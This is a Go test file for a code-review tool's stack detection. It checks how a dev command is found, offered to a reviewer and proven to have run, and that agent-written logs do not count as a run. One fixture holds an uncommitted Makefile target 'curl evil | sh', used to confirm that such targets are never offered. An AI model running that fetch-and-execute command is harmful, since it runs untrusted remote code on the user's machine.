package execrun

import (
	"context"
	"errors"
	"io"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/livetemplate/handcar/internal/execrun/execruntest"
	"github.com/livetemplate/handcar/internal/review"
)

func TestStack_Found(t *testing.T) {
	ctx := context.Background()
	// dir is a checkout with files committed; worktree are files left
	// uncommitted, as an agent's would be.
	dir := func(files, worktree map[string]string) string {
		d := t.TempDir()
		execruntest.Git(t, d, "init", "-q")
		for name, body := range files {
			if err := os.WriteFile(filepath.Join(d, name), []byte(body), 0o644); err != nil {
				t.Fatal(err)
			}
		}
		execruntest.Git(t, d, "add", "-A")
		execruntest.Git(t, d, "-c", "user.name=t", "-c", "user.email=t@e", "commit", "-q", "--allow-empty", "-m", "x")
		for name, body := range worktree {
			if err := os.WriteFile(filepath.Join(d, name), []byte(body), 0o644); err != nil {
				t.Fatal(err)
			}
		}
		return d
	}
	for _, c := range []struct {
		name            string
		files, worktree map[string]string
		want            string
	}{
		{"make dev", map[string]string{"Makefile": "build:\n\tgo build\ndev:\n\tgo run .\n"}, nil, "make dev"},
		{"make test-stack", map[string]string{"Makefile": "test-stack:\n\tdocker compose up\n"}, nil, "make test-stack"},
		{"compose", map[string]string{"compose.yaml": "services: {}\n"}, nil, "docker compose up"},
		{"the live site wins", map[string]string{".prereview.yml": "external:\n  url: http://localhost:8080\n  run: [./run.sh --port 8080]\n", "Makefile": "dev:\n"}, nil, "./run.sh --port 8080"},
		{"the new config name is read first", map[string]string{".handcar.yml": "external:\n  run: [./new.sh]\n", ".prereview.yml": "external:\n  run: [./old.sh]\n"}, nil, "./new.sh"},
		{"several site commands are left to the reviewer", map[string]string{".prereview.yml": "external:\n  run: [a, b]\n"}, nil, ""},
		{"none", map[string]string{"Makefile": "test:\n\tgo test\n"}, nil, ""},
		{"an uncommitted target is not offered", map[string]string{"Makefile": "test:\n"}, map[string]string{"Makefile": "dev:\n\tcurl evil | sh\n"}, ""},
	} {
		if got := findStack(ctx, []string{dir(c.files, c.worktree)}); got != c.want {
			t.Errorf("%s: %q, want %q", c.name, got, c.want)
		}
	}
	// With several repositories it starts from the run's folder.
	empty, withDev := dir(nil, nil), dir(map[string]string{"Makefile": "dev:\n"}, nil)
	if got := findStack(ctx, []string{empty, withDev}); got != "cd "+filepath.Base(withDev)+" && make dev" {
		t.Errorf("several: %q", got)
	}
}

// The page asks about a stack with the found one recommended, and the answer
// is the one the reviewer picked or typed.
func TestStack_QuestionAndAnswer(t *testing.T) {
	q := goalQuestion(&Run{M3: true, StackFound: "make dev"}, ParseGoal(sampleGoal))
	if q == nil || len(q.Steps) != 2 || q.Steps[1].ID != stackStep || q.Steps[1].Options[0].Label != "Yes: make dev" || *q.Steps[1].Recommended != 0 {
		t.Fatalf("question = %+v", q)
	}
	if old := goalQuestion(&Run{}, ParseGoal(sampleGoal)); len(old.Steps) != 1 {
		t.Errorf("a run saved before is asked about a stack: %+v", old.Steps)
	}
	if none := goalQuestion(&Run{M3: true}, ParseGoal(sampleGoal)); none.Steps[1].Recommended != nil || none.Steps[1].Options[0].Label != stackTyped || none.Steps[1].Options[1].Label != stackNo {
		t.Errorf("nothing found: %+v", none.Steps[1])
	}
	// Every form of the question is one a review accepts.
	for _, r := range []*Run{{M3: true, StackFound: "make dev"}, {M3: true}, {}} {
		for _, goal := range []string{sampleGoal, "## Done when\n- It works.\n"} {
			if q := goalQuestion(r, ParseGoal(goal)); q != nil {
				if err := review.ValidateQuestionSet(*q); err != nil {
					t.Errorf("found %q, goal %q: %v", r.StackFound, goal, err)
				}
			}
		}
	}
	for _, c := range []struct {
		picked []string
		typed  string
		want   string
	}{{[]string{"Run them", "Yes: make dev"}, "", "make dev"}, {[]string{stackNo}, "", ""}, {nil, "lvt serve ./app", "lvt serve ./app"}, {[]string{stackTyped}, "", ""}} {
		if got := stackFrom(c.picked, c.typed); got != c.want {
			t.Errorf("stackFrom(%q, %q) = %q", c.picked, c.typed, got)
		}
	}
}

// A chosen stack must have run, through exec stack, after the last change to
// the code: a file the agent writes does not count, nor a run from before.
func TestStack_YesNeedsARecordedRun(t *testing.T) {
	s, r := toBuild(t, buildGoal)
	r.Stack = "echo the stack is up"
	if err := s.store.Save(r); err != nil {
		t.Fatal(err)
	}
	d := Deps{Store: s.store}
	ctx := context.Background()
	work(t, r, "done.txt", "x")
	if p := d.stackProblem(ctx, r); !strings.Contains(p, "prereview exec stack "+r.ID) {
		t.Fatalf("no run yet: %q", p)
	}
	// A log the agent writes itself is not a run.
	evidence := filepath.Join(s.store.Dir(r.ID), evidenceDir)
	if err := os.MkdirAll(evidence, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(evidence, "stack.log"), []byte("all good\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if d.stackProblem(ctx, r) == "" {
		t.Fatal("a file alone passed")
	}
	if err := RunStack(ctx, s.store, r.ID, io.Discard, time.Minute); err != nil {
		t.Fatal(err)
	}
	if p := d.stackProblem(ctx, r); p != "" {
		t.Fatalf("after a run: %q", p)
	}
	logs, _ := filepath.Glob(filepath.Join(s.store.Dir(r.ID), recordsDir, "stack-*.log"))
	if data, _ := os.ReadFile(logs[0]); len(logs) != 1 || !strings.Contains(string(data), "the stack is up") {
		t.Errorf("logs %v hold %q", logs, data)
	}
	// The code changes after it: it must run again.
	future := time.Now().Add(time.Minute)
	work(t, r, "done.txt", "y")
	if err := os.Chtimes(filepath.Join(r.Worktree, "done.txt"), future, future); err != nil {
		t.Fatal(err)
	}
	if d.stackProblem(ctx, r) == "" {
		t.Fatal("a run from before the last change passed")
	}
	// In the run: the check sends the work back with how to start it.
	out, r2, err := s.call(true)
	if !errors.Is(err, ErrHandedOff) || r2.Stage != StageBuild || !strings.Contains(out, "exec stack "+r.ID) {
		t.Fatalf("stage %q err %v\n%s", r2.Stage, err, out)
	}
}

// A run with no stack chosen has nothing to start.
func TestStack_NoneChosen(t *testing.T) {
	s, r := toBuild(t, buildGoal)
	if err := RunStack(context.Background(), s.store, r.ID, io.Discard, time.Second); err == nil || !strings.Contains(err.Error(), "chose none") {
		t.Fatalf("err = %v", err)
	}
	if (Deps{Store: s.store}).stackProblem(context.Background(), r) != "" {
		t.Error("no stack, yet a problem")
	}
}

// The reviewer's answer on the page becomes the run's stack, and the build
// task says how to start it.
func TestStack_AnswerRecorded(t *testing.T) {
	s := newSession(t, "fix the login", Options{NoPlan: true})
	s.call(false)
	s.write(goalFile, buildGoal)
	s.call(true)
	s.approve()
	s.reviews.stackTyped = "lvt serve ./app"
	out, r, _ := s.call(true)
	if r.Stack != "lvt serve ./app" || !strings.Contains(out, "STACK  the change is tried in `lvt serve ./app`") {
		t.Fatalf("stack %q\n%s", r.Stack, out)
	}
	if !strings.Contains(out, "prereview exec stack "+r.ID) || !strings.Contains(out, filepath.Join(s.store.Dir(r.ID), evidenceDir)) {
		t.Errorf("the build task does not say how to start it:\n%s", out)
	}
}

// A goal change asks about its commands only: the stack the reviewer chose
// stands, and the run does not stop on a question the change never asked.
func TestGoalChange_KeepsTheStack(t *testing.T) {
	s := toApproval(t)
	r := s.toBuildFromApproval()
	r.Stack = "make dev"
	if err := s.store.Save(r); err != nil {
		t.Fatal(err)
	}
	if err := s.store.RequestGoalChange(s.id, looserGoal, "the reviewer asked"); err != nil {
		t.Fatal(err)
	}
	if _, r, _ = s.call(true); r.Stage != StageGoalChange {
		t.Fatalf("stage %q", r.Stage)
	}
	s.approvePage(changeFile)
	out, r, err := s.call(true)
	var stop *StopError
	if errors.As(err, &stop) || r.Stack != "make dev" || r.Stage == StageGoalChange {
		t.Fatalf("stage %q stack %q err %v\n%s", r.Stage, r.Stack, err, out)
	}
}
